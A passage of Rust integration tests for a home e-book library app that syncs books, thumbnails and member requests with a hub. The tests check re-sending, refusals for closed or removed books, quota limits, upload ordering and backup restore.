        .find_map(|(kind, _, data)| (kind == "delivery").then_some(data))
        .flatten()
        .unwrap();
    assert_eq!(item["publication"], new_id.as_str());
    assert_eq!(item["title"], "Gamma");
}

/// Regression (found by `hub_smoke.mjs`, 2026-11-23): a request for a book that is
/// being sent again right now (another task of the library took the same request) is
/// left for later, not refused: a refusal ended the member's wait half a second before
/// the book came.
#[tokio::test]
async fn a_request_for_a_book_being_uploaded_waits_instead_of_being_refused() {
    use shelfgauge::profiles::ProfileId;

    let hub = TestHub::start().await;
    let lib = showcase_library(&hub).await;
    let phone = lib.phone(&hub).await;
    let gamma = lib.book("closed/gamma.fb2");
    assert_eq!(lib.publish(gamma).await, "published");
    let old = lib.shelf()[0].clone();
    let old_id = old.publication.unwrap().to_string();
    expire_on_hub(&hub, &lib, &old_id).await;
    let book = catalog_id(&lib, "closed/gamma.fb2");
    ask(
        &hub,
        &phone.token,
        &phone.key,
        &book,
        shelfgauge::annotations::now(),
    )
    .await;

    // Another task is uploading the book: its shelf entry says so meanwhile.
    let upload = lib
        .state
        .hold_publishing(ProfileId::FIRST, &old.content_key)
        .unwrap();
    shelfgauge::hub_client::store::set_state(
        &lib.userdata.lock(),
        ProfileId::FIRST,
        &old.content_key,
        shelfgauge::hub_client::store::ShelfState::Uploading,
        None,
    )
    .unwrap();
    lib.sync().await;
    let answer = request_answer(&hub, &phone.token, &phone.key, &book)
        .await
        .expect("still asked");
    // The receipt (V3 Phase 45): the library took the request up.
    assert_eq!(answer["state"], "seen", "not refused: {answer}");
    assert!(answer["updated_at"].as_i64().unwrap() > 0);

    // Once that upload is over, the request is served, although the library pulled
    // back its own `seen` over the request it kept meanwhile.
    drop(upload);
    lib.sync().await;
    assert_eq!(
        request_answer(&hub, &phone.token, &phone.key, &book).await,
        None,
        "served"
    );
    assert_ne!(
        lib.shelf()[0].publication.unwrap().to_string(),
        old_id,
        "a new publication"
    );
}

/// Regression (Phase 31.6): a request pulled at a tick, before the full round noticed
/// that the copy expired, must send the book again, not be answered with nothing (the
/// shelf entry still said `published`).
#[tokio::test]
async fn a_request_for_a_copy_expired_since_the_last_round_sends_it_again() {
    use shelfgauge::hub_client::store::ShelfState;

    let hub = TestHub::start().await;
    let lib = showcase_library(&hub).await;
    let phone = lib.phone(&hub).await;
    let gamma = lib.book("closed/gamma.fb2");
    assert_eq!(lib.publish(gamma).await, "published");
    let old_id = lib.shelf()[0].publication.unwrap().to_string();
    expire_on_hub(&hub, &lib, &old_id).await;
    assert_eq!(
        lib.shelf()[0].state,
        ShelfState::Published,
        "not noticed yet"
    );

    // As the tick's pull keeps it.
    let book = catalog_id(&lib, "closed/gamma.fb2");
    ask(
        &hub,
        &phone.token,
        &phone.key,
        &book,
        shelfgauge::annotations::now(),
    )
    .await;
    let plain = serde_json::json!({
        "book": book, "reason": null, "state": "pending", "updated_at": 1,
    })
    .to_string();
    lib.userdata
        .lock()
        .execute(
            "INSERT INTO hub_requests (profile_id, kind, record_id, plain, pulled_at)
             VALUES (?1, 'book_request', ?2, ?3, 1)",
            rusqlite::params![
                shelfgauge::profiles::ProfileId::FIRST.0,
                book,
                plain.into_bytes()
            ],
        )
        .unwrap();
    assert_eq!(
        shelfgauge::web::hub_sync::serve_pulled_requests(&lib.state).await,
        Some(1)
    );
    let entry = lib.shelf()[0].clone();
    assert_eq!(entry.state, ShelfState::Published);
    let new_id = entry.publication.unwrap().to_string();
    assert_ne!(new_id, old_id, "sent again");
    let (status, _) = hub.blob(&phone.token, &new_id, "manifest").await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(
        request_answer(&hub, &phone.token, &phone.key, &book).await,
        None
    );

    // A copy still on the hub is not sent twice.
    lib.userdata
        .lock()
        .execute(
            "INSERT INTO hub_requests (profile_id, kind, record_id, plain, pulled_at)
             VALUES (?1, 'book_request', ?2, ?3, 2)",
            rusqlite::params![
                shelfgauge::profiles::ProfileId::FIRST.0,
                book,
                serde_json::json!({
                    "book": book, "reason": null, "state": "pending", "updated_at": 2,
                })
                .to_string()
                .into_bytes()
            ],
        )
        .unwrap();
    assert_eq!(
        shelfgauge::web::hub_sync::serve_pulled_requests(&lib.state).await,
        Some(1)
    );
    assert_eq!(
        lib.shelf()[0].publication.unwrap().to_string(),
        new_id,
        "unchanged"
    );
}

/// Phase 31.6: only the requesting member's own shelf lets a book from a closed folder
/// out: another member's shelf book is refused as `closed`, and a shelf book no longer
/// in the library as `missing`.
#[tokio::test]
async fn shelf_requests_are_refused_for_another_members_book_and_a_removed_one() {
    let hub = TestHub::start().await;
    let lib = showcase_library(&hub).await;
    let phone = lib.phone(&hub).await;
    let (token, key) = member_device(&hub, &lib, "Olga").await;
    let gamma = lib.book("closed/gamma.fb2");
    assert_eq!(lib.publish(gamma).await, "published");
    let gamma_id = lib.shelf()[0].publication.unwrap().to_string();
    expire_on_hub(&hub, &lib, &gamma_id).await;

    // Olga forges a request for the owner's shelf book.
    let book = catalog_id(&lib, "closed/gamma.fb2");
    ask(&hub, &token, &key, &book, shelfgauge::annotations::now()).await;
    lib.sync().await;
    let answer = request_answer(&hub, &token, &key, &book).await.unwrap();
    assert_eq!(answer["state"], "refused");
    assert_eq!(answer["reason"], "closed");

    // The book leaves the library: the owner's own request is refused as missing.
    std::fs::remove_file(lib.root().join("closed/gamma.fb2")).unwrap();
    lib.rescan();
    ask(
        &hub,
        &phone.token,
        &phone.key,
        &book,
        shelfgauge::annotations::now(),
    )
    .await;
    lib.sync().await;
    let answer = request_answer(&hub, &phone.token, &phone.key, &book)
        .await
        .unwrap();
    assert_eq!(answer["state"], "refused");
    assert_eq!(answer["reason"], "missing");
}

/// The content key of the library's book `file`.
fn content_key(lib: &Lib, file: &str) -> Vec<u8> {
    let index = rusqlite::Connection::open(lib.library.db_path()).unwrap();
    index
        .query_row(
            "SELECT content_hash FROM books WHERE id = ?1",
            [lib.book(file)],
            |r| r.get(0),
        )
        .unwrap()
}

/// Puts book `file` on the shelf of the member with `token` as their device does when
/// it opens a link to `publication`: a personal shelf entry, which the library never
/// sees (V3 Phase 42).
async fn shelve_by_link(
    hub: &TestHub,
    lib: &Lib,
    token: &str,
    personal: &PersonalKey,
    file: &str,
    publication: &str,
) {
    let content = content_key(lib, file);
    common::hub::push_personal(
        hub,
        token,
        personal,
        "shelf_item",
        &keys::content_id(&content),
        Some(serde_json::json!({
            "authors": "", "book_key": null, "content_key": URL_SAFE_NO_PAD.encode(&content),
            "format_version": 2, "instance": "Home library", "kind": "upload",
            "publication": publication, "title": file,
            "updated_at": shelfgauge::annotations::now(),
        })),
    )
    .await;
}

/// The publication the shelf item of book `file` names on the member's account.
async fn shelved_publication(
    hub: &TestHub,
    lib: &Lib,
    token: &str,
    key: &AccountKey,
    file: &str,
) -> String {
    let id = keys::shelf_id(key, &content_key(lib, file));
    common::hub::pull_records(hub, token, key)
        .await
        .into_iter()
        .find(|(kind, i, _)| kind == "delivery" && i == &id)
        .and_then(|(_, _, data)| data)
        .expect("on the shelf")["publication"]
        .as_str()
        .unwrap()
        .to_owned()
}

/// Phase 31.6, strict since V3 Phase 42: a member's device puts a book on their shelf
/// by opening a link to another account's publication, a personal shelf entry the
/// library does not learn of. Once that copy expired, the member's request sends the
/// book again from the Showcase, but not from a closed folder (the library cannot tell
/// the link was opened: *strict for now*, relax if members ask for it).
#[tokio::test]
async fn a_book_opened_by_a_link_is_sent_again_from_the_showcase_only() {
    let hub = TestHub::start().await;
    let lib = showcase_library(&hub).await;
    let (_, secret, one_time) = lib.invite_someone(&hub, "Olga").await;
    let member = hub.redeem(&secret, &one_time, "olga").await;
    let token = member.token.clone();
    let key = AccountKey::new(
        URL_SAFE_NO_PAD
            .decode(&member.payload.account_key)
            .unwrap()
            .try_into()
            .unwrap(),
    );
    open_folder(&lib, "sf", true).await;
    for (file, served) in [("sf/inner/beta.fb2", true), ("closed/gamma.fb2", false)] {
        assert_eq!(lib.publish(lib.book(file)).await, "published");
        let owners = lib
            .shelf()
            .into_iter()
            .find(|e| e.content_key == content_key(&lib, file))
            .unwrap()
            .publication
            .unwrap()
            .to_string();
        shelve_by_link(&hub, &lib, &token, &member.personal, file, &owners).await;
        lib.sync().await;
        expire_on_hub(&hub, &lib, &owners).await;

        let book = catalog_id(&lib, file);
        ask(&hub, &token, &key, &book, shelfgauge::annotations::now()).await;
        lib.sync().await;
        let answer = request_answer(&hub, &token, &key, &book).await;
        if served {
            assert_eq!(answer, None, "{file}: served");
            let sent = shelved_publication(&hub, &lib, &token, &key, file).await;
            assert_ne!(sent, owners, "{file}: a new publication");
            let (status, _) = hub.blob(&token, &sent, "manifest").await;
            assert_eq!(status, StatusCode::OK, "{file}: on the hub");
        } else {
            let answer = answer.unwrap();
            assert_eq!(answer["state"], "refused", "{file}");
            assert_eq!(answer["reason"], "closed", "{file}");
        }
    }
}

/// An FB2 book `title` with a cover (a 1×1 PNG).
fn covered(title: &str) -> Vec<u8> {
    const PNG: &str = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==";
    String::from_utf8(fb2_book(title, "Cora"))
        .unwrap()
        .replace(
            "<FictionBook>",
            r#"<FictionBook xmlns:l="http://www.w3.org/1999/xlink">"#,
        )
        .replace(
            "<book-title>",
            r##"<coverpage><image l:href="#c"/></coverpage><book-title>"##,
        )
        .replace(
            "</FictionBook>",
            &format!(r#"<binary id="c" content-type="image/png">{PNG}</binary></FictionBook>"#),
        )
        .into_bytes()
}

#[tokio::test]
async fn thumbnails_are_made_on_request_for_showcase_books_only() {
    use shelfgauge::hub_client::catalog::open;
    use shelfgauge_core::catalog::CatalogPath;
    let hub = TestHub::start().await;
    let lib = Lib::with_books(
        &hub.url,
        "Home library",
        &[
            ("open/covered.fb2", covered("Covered")),
            ("closed/hidden.fb2", covered("Hidden")),
        ],
    );
    lib.create_library(&hub.invite()).await;
    let (token, key) = member_device(&hub, &lib, "Olga").await;
    open_folder(&lib, "open", true).await;
    lib.sync().await;
    let (_, _, entries) = read_catalog(&hub, &lib, &token).await;
    let cover = entries[0].cover.expect("a cover");
    // The closed book's thumbnail id under the same catalog key, as a forger would
    // compute it.
    let catalog_key = shelfgauge::hub_client::catalog::CatalogKey::new(
        lib.value::<Vec<u8>>("SELECT catalog_key FROM hub_catalog")
            .try_into()
            .unwrap(),
    );
    let hidden = shelfgauge_core::catalog::cover_id(
        catalog_key.as_bytes(),
        &catalog_id(&lib, "closed/hidden.fb2").parse().unwrap(),
    );
    common::hub::push_record(
        &hub,
        &token,
        &key,
        "cover_request",
        "covers-1",
        Some(serde_json::json!({
            "covers": [cover.to_string(), hidden.to_string(), "zz"], "updated_at": 1,
        })),
    )
    .await;
    lib.sync().await;
    let path = CatalogPath::Thumbnail(cover);
    let (status, sealed) = hub.catalog_blob(&token, &path.to_string()).await;
    assert_eq!(status, StatusCode::OK);
    let jpeg = open(
        &lib.hub_library().library_id,
        &catalog_key,
        path,
        &sealed,
        1 << 20,
    )
    .unwrap();
    assert_eq!(&jpeg[..2], &[0xff, 0xd8], "a JPEG");
    let (status, _) = hub
        .catalog_blob(&token, &CatalogPath::Thumbnail(hidden).to_string())
        .await;
    assert_eq!(status, StatusCode::NOT_FOUND, "never for a closed book");
    let records = common::hub::pull_records(&hub, &token, &key).await;
    assert!(
        records
            .iter()
            .any(|(kind, _, data)| kind == "cover_request" && data.is_none())
    );
    // Closing the folder takes the thumbnail off the hub with the catalog.
    open_folder(&lib, "open", false).await;
    lib.sync().await;
    assert_eq!(
        hub.catalog_blob(&token, &path.to_string()).await.0,
        StatusCode::NOT_FOUND
    );
}

#[tokio::test]
async fn the_pending_check_names_accounts_with_new_requests() {
    let hub = TestHub::start().await;
    let lib = showcase_library(&hub).await;
    let (token, key) = member_device(&hub, &lib, "Olga").await;
    lib.sync().await;
    let library = lib.hub_library();
    let pending = {
        let library = library.clone();
        move || {
            shelfgauge::hub_client::HubClient::new(library.hub_url.clone())
                .pending_requests(&library.token, true)
                .unwrap()
        }
    };
    let none = tokio::task::spawn_blocking(pending.clone()).await.unwrap();
    assert!(none.is_empty());
    ask(&hub, &token, &key, &"11".repeat(16), 1).await;
    let some = tokio::task::spawn_blocking(pending).await.unwrap();
    let member = lib
        .userdata
        .lock()
        .query_row(
            "SELECT profile_id FROM hub_accounts WHERE profile_id <> 1",
            [],
            |r| r.get::<_, i64>(0),
        )
        .unwrap();
    let account = lib.account_of(ProfileId(member)).unwrap();
    assert_eq!(some.len(), 1);
    assert_eq!(Some(&some[0].0), account.account.as_ref());
    assert!(
        some[0].1 > account.last_seq,
        "ahead of the library's cursor"
    );
    // `online`: the member's device learns that the library's computer is online,
    // and no more once the library stops saying so.
    let online_at = || async {
        hub.api(Method::GET, "account", Some(&token), None).await.1["library_online_at"].clone()
    };
    assert!(online_at().await.is_i64(), "checked in with online");
    let quiet = {
        let library = library.clone();
        move || {
            shelfgauge::hub_client::HubClient::new(library.hub_url.clone())
                .pending_requests(&library.token, false)
                .unwrap()
        }
    };
    tokio::task::spawn_blocking(quiet).await.unwrap();
    assert!(online_at().await.is_null());
}

/// Phase 31.7: with a hub that holds calls, the worker's watcher wakes it as soon as
/// a member's device asks, so the request is served within seconds, not at the next
/// 30 s tick.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_request_is_served_within_seconds_of_its_push() {
    let hub = TestHub::start().await;
    let lib = showcase_library(&hub).await;
    let (token, key) = member_device(&hub, &lib, "Olga").await;
    open_folder(&lib, "sf", true).await;
    lib.sync().await;
    let worker = shelfgauge::web::hub_sync::start(lib.state.clone());
    // The worker's first round (at start) is over before the member asks.
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(20);
    while lib.account().unwrap().synced_at.is_none() {
        assert!(std::time::Instant::now() < deadline, "no first round");
        tokio::time::sleep(std::time::Duration::from_millis(50)).await;
    }
    tokio::time::sleep(std::time::Duration::from_secs(1)).await;
    let beta = catalog_id(&lib, "sf/inner/beta.fb2");
    let asked = std::time::Instant::now();
    ask(&hub, &token, &key, &beta, shelfgauge::annotations::now()).await;
    loop {
        if request_answer(&hub, &token, &key, &beta).await.is_none() {
            break;
        }
        assert!(
            asked.elapsed() < std::time::Duration::from_secs(10),
            "not served before the next tick"
        );
        tokio::time::sleep(std::time::Duration::from_millis(100)).await;
    }
    let records = common::hub::pull_records(&hub, &token, &key).await;
    assert!(
        records.iter().any(|(kind, _, data)| kind == "delivery"
            && data.as_ref().is_some_and(|d| d["title"] == "Beta"))
    );
    worker.abort();
}

/// Regression (found 2026-11-29 on staging): a member who joined after the worker's
/// last round of the library (the account list, every `sync_interval_minutes`) had
/// their first request wait for the next one, minutes; the watcher now asks for the
/// list at once when the hub names an account the library does not know.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_new_members_first_request_is_served_within_seconds() {
    let hub = TestHub::start().await;
    let lib = showcase_library(&hub).await;
    open_folder(&lib, "sf", true).await;
    lib.sync().await;
    let worker = shelfgauge::web::hub_sync::start(lib.state.clone());
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(20);
    while lib.account().unwrap().synced_at.is_none() {
        assert!(std::time::Instant::now() < deadline, "no first round");
        tokio::time::sleep(std::time::Duration::from_millis(50)).await;
    }
    tokio::time::sleep(std::time::Duration::from_secs(1)).await;
    // The member joins after the round: the library has not listed them yet.
    let (token, key) = member_device(&hub, &lib, "Olga").await;
    let beta = catalog_id(&lib, "sf/inner/beta.fb2");
    let asked = std::time::Instant::now();
    ask(&hub, &token, &key, &beta, shelfgauge::annotations::now()).await;
    loop {
        if request_answer(&hub, &token, &key, &beta).await.is_none() {
            break;
        }
        assert!(
            asked.elapsed() < std::time::Duration::from_secs(10),
            "not served before the next round of the library"
        );
        tokio::time::sleep(std::time::Duration::from_millis(100)).await;
    }
    worker.abort();
}

/// The answer to the member's request for `book`: `None` once served (deleted).
async fn answered(hub: &TestHub, token: &str, key: &AccountKey, book: &str) -> Option<String> {
    request_answer(hub, token, key, book)
        .await
        .map(|answer| answer["reason"].as_str().unwrap_or_default().to_owned())
}

/// Phase 31.7: requests are checked against a cached build of the catalog, which is
/// never used after the Showcase or the index changed.
#[tokio::test]
async fn a_cached_catalog_never_outlives_a_closed_folder_or_a_scan() {
    let hub = TestHub::start().await;
    let lib = showcase_library(&hub).await;
    let (token, key) = member_device(&hub, &lib, "Olga").await;
    open_folder(&lib, "sf", true).await;
    lib.sync().await;
    // Served from the Showcase: the build is cached now.
    let beta = catalog_id(&lib, "sf/inner/beta.fb2");
    ask(&hub, &token, &key, &beta, shelfgauge::annotations::now()).await;
    lib.sync().await;
    assert_eq!(answered(&hub, &token, &key, &beta).await, None);
    // The folder closes: the next request is checked against the Showcase now.
    open_folder(&lib, "sf", false).await;
    let alpha = catalog_id(&lib, "sf/alpha.fb2");
    ask(&hub, &token, &key, &alpha, shelfgauge::annotations::now()).await;
    lib.sync().await;
    assert_eq!(
        answered(&hub, &token, &key, &alpha).await.as_deref(),
        Some("closed")
    );
    // A book new in an open folder is found after the scan.
    open_folder(&lib, "sf", true).await;
    std::fs::write(lib.root().join("sf/delta.fb2"), fb2_book("Delta", "Dina")).unwrap();
    lib.rescan();
    let delta = catalog_id(&lib, "sf/delta.fb2");
    ask(&hub, &token, &key, &delta, shelfgauge::annotations::now()).await;
    lib.sync().await;
    assert_eq!(answered(&hub, &token, &key, &delta).await, None);
}

/// One call seen by [`recording_hub`]: method, path, when it started and ended.
#[derive(Debug, Clone)]
struct Seen {
    method: Method,
    path: String,
    started: std::time::Instant,
    ended: std::time::Instant,
}

/// Serves `hub`'s app on another loopback port, recording every call and failing the
/// `fail_at`-th blob upload (counted from 1) with a 500; its URL and the record.
async fn recording_hub(
    hub: &TestHub,
    fail_at: Option<usize>,
) -> (String, Arc<std::sync::Mutex<Vec<Seen>>>) {
    use axum::extract::Request;
    use axum::middleware::Next;
    use axum::response::IntoResponse;
    let seen = Arc::new(std::sync::Mutex::new(Vec::new()));
    let blobs = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let record = Arc::clone(&seen);
    // The hub answers only to its own address.
    let host = header::HeaderValue::from_str(hub.url.trim_start_matches("http://")).unwrap();
    let app = hub.app.clone().layer(axum::middleware::from_fn(
        move |mut req: Request, next: Next| {
            let (record, blobs) = (Arc::clone(&record), Arc::clone(&blobs));
            req.headers_mut().insert(header::HOST, host.clone());
            async move {
                let (method, path) = (req.method().clone(), req.uri().path().to_owned());
                let started = std::time::Instant::now();
                let blob = method == Method::PUT && path.starts_with("/api/pub/");
                let n = if blob {
                    blobs.fetch_add(1, std::sync::atomic::Ordering::SeqCst) + 1
                } else {
                    0
                };
                let response = if blob && Some(n) == fail_at {
                    StatusCode::INTERNAL_SERVER_ERROR.into_response()
                } else {
                    next.run(req).await
                };
                record.lock().unwrap().push(Seen {
                    method,
                    path,
                    started,
                    ended: std::time::Instant::now(),
                });
                response
            }
        },
    ));
    let port = serve(app).await;
    (format!("http://127.0.0.1:{port}"), seen)
}

/// A library whose book `long.txt` is published in several parts, on `hub` reached
/// through `url`.
async fn long_book_library(hub: &TestHub) -> (Lib, i64) {
    let paragraph = "A line of a long book that goes on and on. ".repeat(20);
    let text = (0..3000)
        .map(|n| format!("{n} {paragraph}\n\n"))
        .collect::<String>();
    let lib = Lib::with_books(&hub.url, "Home library", &[("long.txt", text.into_bytes())]);
    lib.create_library(&hub.invite()).await;
    let book = lib.book("long.txt");
    (lib, book)
}

/// Points `lib` at the hub URL `url`.
fn point_at(lib: &Lib, url: &str) {
    lib.userdata
        .lock()
        .execute("UPDATE hub_library SET hub_url = ?1", [url])
        .unwrap();
}

/// Phase 31.7: a book's blobs go several at a time, the manifest last, only after
/// every other blob was stored.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn the_manifest_is_uploaded_after_every_other_blob() {
    let hub = TestHub::start().await;
    let (lib, book) = long_book_library(&hub).await;
    let (url, seen) = recording_hub(&hub, None).await;
    point_at(&lib, &url);
    assert_eq!(lib.publish(book).await, "published");
    let puts: Vec<Seen> = (seen.lock().unwrap().iter())
        .filter(|s| s.method == Method::PUT && s.path.starts_with("/api/pub/"))
        .cloned()
        .collect();
    assert!(puts.len() > 4, "several parts: {}", puts.len());
    let manifest = puts.iter().find(|s| s.path.ends_with("/manifest")).unwrap();
    for other in puts.iter().filter(|s| !s.path.ends_with("/manifest")) {
        assert!(
            other.ended <= manifest.started,
            "{} after the manifest",
            other.path
        );
    }
    assert_eq!(
        lib.shelf()[0].state,
        shelfgauge::hub_client::store::ShelfState::Published
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_failed_blob_deletes_the_partial_copy_and_restores_the_shelf() {
    let hub = TestHub::start().await;
    let (lib, book) = long_book_library(&hub).await;
    let (url, seen) = recording_hub(&hub, Some(2)).await;
    point_at(&lib, &url);
    assert_ne!(lib.publish(book).await, "published");
    let seen = seen.lock().unwrap().clone();
    assert!(
        !seen.iter().any(|s| s.path.ends_with("/manifest")),
        "no manifest after a failure"
    );
    assert!(
        seen.iter()
            .any(|s| s.method == Method::DELETE && s.path.starts_with("/api/pub/")),
        "the partial copy is deleted"
    );
    assert!(lib.shelf().is_empty(), "the shelf entry is gone again");
    let token = lib.hub_library().token;
    let listed = tokio::task::spawn_blocking(move || {
        shelfgauge::hub_client::HubClient::new(shelfgauge::hub_client::HubUrl::parse(&url).unwrap())
            .publications(&token)
            .unwrap()
    })
    .await
    .unwrap();
    assert!(listed.is_empty(), "nothing left on the hub");
}

/// A library on `hub` with `count` covered books in `open/` (`Book 000`, ...), each
/// added one second after the one before, the folder on the Showcase and the
/// catalog uploaded.
async fn covered_library(hub: &TestHub, count: usize) -> Lib {
    let books: Vec<(String, Vec<u8>)> = (0..count)
        .map(|n| (format!("open/{n:03}.fb2"), covered(&format!("Book {n:03}"))))
        .collect();
    let files: Vec<(&str, Vec<u8>)> = books.iter().map(|(p, b)| (p.as_str(), b.clone())).collect();
    let lib = Lib::with_books(&hub.url, "Home library", &files);
    let index = rusqlite::Connection::open(lib.library.db_path()).unwrap();
    index
        .execute("UPDATE books SET added_at = 1000000 + id", [])
        .unwrap();
    drop(index);
    lib.create_library(&hub.invite()).await;
    open_folder(&lib, "open", true).await;
    lib.sync().await;
    lib
}

/// The titles of the catalog entries whose thumbnails are on the hub.
async fn titles_with_thumbnails(hub: &TestHub, lib: &Lib, token: &str) -> Vec<String> {
    let (_, _, entries) = read_catalog(hub, lib, token).await;
    let mut out = Vec::new();
    for entry in entries {
        let path = shelfgauge_core::catalog::CatalogPath::Thumbnail(entry.cover.unwrap());
        if hub.catalog_blob(token, &path.to_string()).await.0 == StatusCode::OK {
            out.push(entry.title);
        }
    }
    out.sort();
    out
}

/// Phase 31.7: the worker uploads the Showcase's thumbnails ahead of any request, a
/// batch at a tick, the books the Explore page shows first (newest) first.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn thumbnails_go_up_ahead_newest_first_a_batch_at_a_time() {
    use shelfgauge::web::hub_sync::{Ahead, thumbnails_ahead_once};
    let hub = TestHub::start().await;
    let lib = covered_library(&hub, 250).await;
    let (token, _) = member_device(&hub, &lib, "Olga").await;
    assert_eq!(
        thumbnails_ahead_once(&lib.state).await,
        Some(Ahead::Uploaded(100))
    );
    // The newest 100: books 150 to 249.
    let up = titles_with_thumbnails(&hub, &lib, &token).await;
    let newest: Vec<String> = (150..250).map(|n| format!("Book {n:03}")).collect();
    assert_eq!(up, newest);
    assert_eq!(
        thumbnails_ahead_once(&lib.state).await,
        Some(Ahead::Uploaded(100))
    );
    assert_eq!(
        thumbnails_ahead_once(&lib.state).await,
        Some(Ahead::Uploaded(50))
    );
    assert_eq!(thumbnails_ahead_once(&lib.state).await, Some(Ahead::Done));
    assert_eq!(
        lib.value::<i64>("SELECT count(*) FROM hub_catalog_covers"),
        250
    );
    assert_eq!(
        lib.value::<i64>("SELECT count(*) FROM hub_catalog_covers WHERE size > 0"),
        250,
        "sizes noted"
    );
    // A book leaving the Showcase takes its thumbnail with it, as before.
    std::fs::remove_file(lib.root().join("open/249.fb2")).unwrap();
    lib.rescan();
    lib.sync().await;
    assert_eq!(
        lib.value::<i64>("SELECT count(*) FROM hub_catalog_covers"),
        249
    );
}

/// Phase 31.7: thumbnails ahead take at most 5 % of the library's quota; a member's
/// request for one past it is still served.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn thumbnails_ahead_keep_to_their_share_of_the_quota() {
    use shelfgauge::web::hub_sync::{Ahead, thumbnails_ahead_once};
    // 5 % of 40 000 bytes: room for a few thumbnails.
    let hub = TestHub::start_with(|c| c.quotas.max_bytes = 40_000).await;
    let lib = covered_library(&hub, 20).await;
    let (token, key) = member_device(&hub, &lib, "Olga").await;
    let first = thumbnails_ahead_once(&lib.state).await;
    let Some(Ahead::Uploaded(made)) = first else {
        panic!("{first:?}");
    };
    assert!((1..20).contains(&made), "{made}");
    let bytes = lib.value::<i64>("SELECT sum(size) FROM hub_catalog_covers");
    assert!(bytes <= 2000, "{bytes}");
    assert_eq!(
        thumbnails_ahead_once(&lib.state).await,
        Some(Ahead::Done),
        "capped"
    );
    // On request: made past the cap.
    let (_, _, entries) = read_catalog(&hub, &lib, &token).await;
    let missing = (entries.iter())
        .find(|e| e.title == "Book 000")
        .and_then(|e| e.cover)
        .unwrap();
    common::hub::push_record(
        &hub,
        &token,
        &key,
        "cover_request",
        "covers-1",
        Some(serde_json::json!({ "covers": [missing.to_string()], "updated_at": 1 })),
    )
    .await;
    lib.sync().await;
    let path = shelfgauge_core::catalog::CatalogPath::Thumbnail(missing);
    assert_eq!(
        hub.catalog_blob(&token, &path.to_string()).await.0,
        StatusCode::OK
    );
}

/// Phase 31.7: the hub's quota answer stops the pass (the worker waits for the next
/// full round); a member's request is still served once there is room.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_full_quota_stops_the_thumbnails_ahead() {
    use shelfgauge::hub::LibraryQuotas;
    use shelfgauge::web::hub_sync::{Ahead, thumbnails_ahead_once};
    let hub = TestHub::start().await;
    let lib = covered_library(&hub, 20).await;
    let (token, key) = member_device(&hub, &lib, "Olga").await;
    let set_quota = |extra: u64| {
        let summary = hub.state.hub().libraries().unwrap().pop().unwrap();
        let quotas = LibraryQuotas {
            max_bytes: Some(summary.usage.bytes + extra),
            max_publications: None,
        };
        assert!(
            hub.state
                .hub()
                .set_library_quotas(summary.id, &quotas)
                .unwrap()
        );
    };
    set_quota(10);
    assert_eq!(thumbnails_ahead_once(&lib.state).await, Some(Ahead::Quota));
    assert_eq!(
        lib.value::<i64>("SELECT count(*) FROM hub_catalog_covers"),
        0
    );
    set_quota(1 << 20);
    let (_, _, entries) = read_catalog(&hub, &lib, &token).await;
    let cover = entries[0].cover.unwrap();
    common::hub::push_record(
        &hub,
        &token,
        &key,
        "cover_request",
        "covers-1",
        Some(serde_json::json!({ "covers": [cover.to_string()], "updated_at": 1 })),
    )
    .await;
    lib.sync().await;
    let path = shelfgauge_core::catalog::CatalogPath::Thumbnail(cover);
    assert_eq!(
        hub.catalog_blob(&token, &path.to_string()).await.0,
        StatusCode::OK
    );
}

/// V3 Phase 42: when the hub loses a member's personal records, the library puts back
/// the bytes it kept, which the member's device opens as before; never over what a
/// device wrote since.
#[tokio::test]
async fn a_members_lost_records_come_back_from_the_librarys_backup() {
    use shelfgauge::hub_client::{HubClient, HubUrl, backup};

    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let (anna, secret, one_time) = lib.invite_someone(&hub, "Anna").await;
    let member = hub.redeem(&secret, &one_time, "anna").await;
    for (id, note) in [("n1", "first"), ("n2", "second")] {
        common::hub::push_personal(
            &hub,
            &member.token,
            &member.personal,
            "annotation",
            id,
            Some(serde_json::json!({ "note": note })),
        )
        .await;
    }
    lib.sync().await;
    let sealed = |records: Vec<(String, String, Option<Vec<u8>>)>| {
        let mut p: Vec<_> = (records.into_iter())
            .filter(|(kind, _, data)| kind == "p" && data.is_some())
            .map(|(_, id, data)| (id, data.unwrap()))
            .collect();
        p.sort();
        p
    };
    let before = sealed(hub.records(&member.token).await);
    assert_eq!(before.len(), 2);

    // The hub loses them.
    let db = rusqlite::Connection::open(hub._dir.path().join("hub.sqlite")).unwrap();
    db.execute("DELETE FROM records WHERE kind = 'p'", [])
        .unwrap();
    assert!(sealed(hub.records(&member.token).await).is_empty());

    let restore = || {
        let userdata = std::sync::Arc::clone(&lib.userdata);
        let url = HubUrl::parse(&hub.url).unwrap();
        tokio::task::spawn_blocking(move || {
            backup::restore(&userdata, &HubClient::new(url), ProfileId(anna))
        })
    };
    assert_eq!(restore().await.unwrap().unwrap(), 2);
    assert_eq!(sealed(hub.records(&member.token).await), before);
    let opened = member.personal.open(&before[0].0, &before[0].1).unwrap();
    assert_eq!(opened.kind, "annotation");
    // The member's device writes again: no restoring over it.
    common::hub::push_personal(
        &hub,
        &member.token,
        &member.personal,
        "annotation",
        "n3",
        Some(serde_json::json!({ "note": "third" })),
    )
    .await;
    match restore().await.unwrap() {
        Err(backup::RestoreError::Client(e)) => assert_eq!(e.code(), Some("not_empty")),
        other => panic!("{other:?}"),
    }
    // Not for someone whose device this computer is: their marks are in the library
    // itself.
    let userdata = std::sync::Arc::clone(&lib.userdata);
    let url = HubUrl::parse(&hub.url).unwrap();
    let owner = tokio::task::spawn_blocking(move || {
        backup::restore(&userdata, &HubClient::new(url), ProfileId::FIRST)
    })
    .await
    .unwrap();
    assert!(matches!(owner, Err(backup::RestoreError::NoAccount)));
}

#[tokio::test]
async fn deleting_a_member_waits_for_the_hub_and_can_be_cancelled() {
    let hub = TestHub::start().await;
